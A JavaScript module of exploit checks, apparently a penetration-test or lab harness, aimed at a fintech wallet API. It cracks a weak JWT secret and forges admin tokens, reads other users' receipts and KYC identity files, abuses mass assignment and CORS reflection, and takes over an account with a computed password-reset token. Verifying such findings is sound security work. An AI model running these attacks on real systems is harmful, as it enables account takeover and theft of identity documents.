import crypto from 'node:crypto';
import { EVIL_ORIGIN, PEOPLE, PHONES, forget, hs256, http, jwtParts, login, mail, token } from './lib.mjs';

const WORDLIST = ['password', '123456', 'finora', 'changeme', 'secret', 'secret1', 'secret12', 'secret123', 'admin123', 'letmein'];

export const findingsA = [
  {
    id: 'V09', title: 'Recipient lookup returns the whole user row',
    async run() {
      const r = await http('GET', `/users/lookup?phone=${PHONES.fatima}`, { token: await token('usman') });
      const u = r.body.user ?? {};
      return { exploited: r.status === 200 && 'passwordHash' in u, evidence: { status: r.status, fields: Object.keys(u), id: u.id, cnic: u.cnic, passwordHash: u.passwordHash } };
    },
  },
  {
    id: 'V01', title: 'Weak JWT secret cracked; forged admin token accepted',
    async run() {
      const mine = jwtParts((await login('usman')).accessToken);
      const secret = WORDLIST.find((w) => crypto.createHmac('sha256', w).update(mine.signingInput).digest('base64url') === mine.sig);
      if (!secret) return { exploited: false, evidence: { header: mine.header, cracked: false, triedWords: WORDLIST.length } };
      const forged = hs256({ ...mine.payload, role: 'admin', exp: Math.floor(Date.now() / 1000) + 600 }, secret);
      const r = await http('GET', '/admin/users', { token: forged });
      return { exploited: r.status === 200, evidence: { crackedSecret: secret, forgedClaims: { sub: mine.payload.sub, role: 'admin' }, adminUsersStatus: r.status, usersListed: r.body.users?.length } };
    },
  },
  {
    id: 'V06', title: 'Merchant reaches admin API and raises own limit',
    async run() {
      const t = await token('merchant');
      const list = await http('GET', '/admin/users', { token: t });
      const me = (await http('GET', '/me', { token: t })).body.user;
      const patch = await http('PATCH', `/admin/users/${me.id}`, { token: t, json: { dailyLimit: 9_000_000 } });
      return { exploited: list.status === 200 && patch.status === 200, evidence: { listStatus: list.status, patchStatus: patch.status, newLimit: patch.body.user?.dailyLimit } };
    },
  },
  {
    id: 'V08', title: 'Mass assignment on PATCH /me skips KYC',
    async run() {
      const r = await http('PATCH', '/me', { token: await token('ali'), json: { fullName: 'Ali Hassan', kycTier: 2, dailyLimit: 5_000_000, status: 'ACTIVE' } });
      const u = (await http('GET', '/me', { token: await token('ali') })).body.user;
      return { exploited: u.kycTier === 2 && u.status === 'ACTIVE', evidence: { patchStatus: r.status, after: { kycTier: u.kycTier, status: u.status, dailyLimit: u.dailyLimit } } };
    },
  },
  {
    id: 'V05', title: 'BOLA on receipts and KYC files',
    async run() {
      const t = await token('ayesha');
      // Transfer #2 is Usman -> Bilal; Ayesha is neither party. Document #4 is Ali's CNIC front.
      const receipt = await http('GET', '/transactions/2', { token: t });
      const file = await http('GET', '/kyc/documents/4/file', { token: t });
      return {
        exploited: receipt.status === 200 || file.status === 200,
        evidence: { receiptStatus: receipt.status, receiptParties: receipt.body.transaction ? `${receipt.body.transaction.senderWallet.user.fullName} -> ${receipt.body.transaction.recipientWallet.user.fullName}` : null, kycFileStatus: file.status, kycFileType: file.headers['content-type'] },
      };
    },
  },
  {
    id: 'V02', title: 'Refresh token still works after logout',
    async run() {
      const s = await login('fatima');
      await http('POST', '/auth/logout', { token: s.accessToken, headers: { Cookie: `kp_rt=${s.refreshToken}` } });
      const r = await http('POST', '/auth/refresh', { json: { refreshToken: s.refreshToken } });
      forget('fatima'); // this session was deliberately ended
      return { exploited: r.status === 200, evidence: { refreshAfterLogoutStatus: r.status, newAccessToken: typeof r.body.accessToken === 'string' } };
    },
  },
  {
    id: 'V14', title: 'CORS reflects any origin with credentials',
    async run() {
      const r = await http('GET', '/me', { token: await token('ayesha'), headers: { Origin: EVIL_ORIGIN } });
      const acao = r.headers['access-control-allow-origin'];
      const acac = r.headers['access-control-allow-credentials'];
      return { exploited: acao === EVIL_ORIGIN && acac === 'true', evidence: { requestOrigin: EVIL_ORIGIN, acao: acao ?? null, acac: acac ?? null } };
    },
  },
  {
    id: 'C2', title: 'Phone number to account takeover (V09 -> V05 -> V03 -> V02)',
    async run() {
      const victim = 'fatima';
      const t = await token('usman');
      const look = await http('GET', `/users/lookup?phone=${PHONES[victim]}`, { token: t });
      const id = look.body.user?.id;
      if (!id) return { exploited: false, evidence: { step: 'V09 lookup', status: look.status, fields: Object.keys(look.body.user ?? {}) } };
      const docs = [];
      for (let d = 1; d <= 6; d++) docs.push((await http('GET', `/kyc/documents/${d}/file`, { token: t })).status);
      const old = await login(victim);
      const resetToken = Buffer.from(`${id}:${Math.floor(Date.now() / 60_000)}`).toString('base64url');
      const reset = await http('POST', '/auth/reset-password', { json: { token: resetToken, password: 'Pwned@2026!' } });
      const takeover = await http('POST', '/auth/login', { json: { identifier: PEOPLE[victim], password: 'Pwned@2026!' } });
      const oldRefresh = await http('POST', '/auth/refresh', { json: { refreshToken: old.refreshToken } });
      // Put the victim's password back so later runs start clean (same flaw).
      if (reset.status === 200) await http('POST', '/auth/reset-password', { json: { token: resetToken, password: 'Finora@2026' } });
      return {
        exploited: reset.status === 200 && takeover.status === 200,
        evidence: { leakedUserId: id, kycFileStatuses: docs, computedResetToken: resetToken, resetStatus: reset.status, loginWithNewPassword: takeover.status, victimOldRefreshAfterReset: oldRefresh.status },
      };
    },
  },
  {
    id: 'V03', title: 'Predictable, reusable password-reset token',
    async run() {
      const after = Date.now() - 1000;
      const f = await http('POST', '/auth/forgot-password', { json: { email: PEOPLE.usman } });
      const unknown = await http('POST', '/auth/forgot-password', { json: { email: 'nobody@example.pk' } });
      let mailed = null;
      try { mailed = (await mail(PEOPLE.usman, 'Reset', after)).match(/token=([\w-]+)/)?.[1] ?? null; } catch { /* no mail */ }
      const decoded = mailed ? Buffer.from(mailed, 'base64url').toString() : null;
      return {
        exploited: !!decoded && /^\d+:\d+$/.test(decoded),
        evidence: { forgotStatus: f.status, unknownEmailStatus: unknown.status, unknownEmailBody: unknown.body, mailedToken: mailed, decodedToken: decoded },
      };
    },
  },
];
